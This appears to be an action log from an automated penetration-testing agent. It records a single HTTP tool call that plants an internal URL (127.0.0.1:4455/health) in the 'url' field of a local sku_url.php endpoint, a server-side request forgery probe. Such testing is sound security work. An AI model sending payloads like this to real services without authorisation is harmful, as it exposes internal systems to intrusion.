# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, probe /health or /status endpoint on internal API","directly_call_identifier":"ssrf_probe_api_health","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/health","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

